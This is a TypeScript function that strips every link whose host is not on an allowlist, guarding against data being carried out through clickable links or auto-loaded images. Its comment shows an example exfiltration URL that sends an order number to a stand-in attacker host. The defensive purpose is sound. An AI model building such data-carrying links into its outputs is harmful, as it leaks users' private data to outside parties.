/**
 * A link can carry data out: https://evil.example/x?d=ORD-1042 sends the order number as soon as somebody opens it,
 * and an image does it without a click. So only links to hosts that we know survive. A list of bad hosts would never be complete.
 */
const WEB = /(?:[a-z][a-z0-9+.-]*:)?\/\/[^\s<>"'`\])]+/gi;
export function onlyOurLinks(text: string, hosts: readonly string[]): { text: string; removed: number } {
  let removed = 0;
  const clean = text.replace(WEB, (link) => {
    const url = URL.parse(link.startsWith('//') ? `https:${link}` : link); // null when it isn't a real address
    if (url?.protocol === 'https:' && !url.username && !url.port && hosts.includes(url.hostname)) return link;
    removed++;
    return '[link removed]';
  });
  return { text: clean, removed };
}
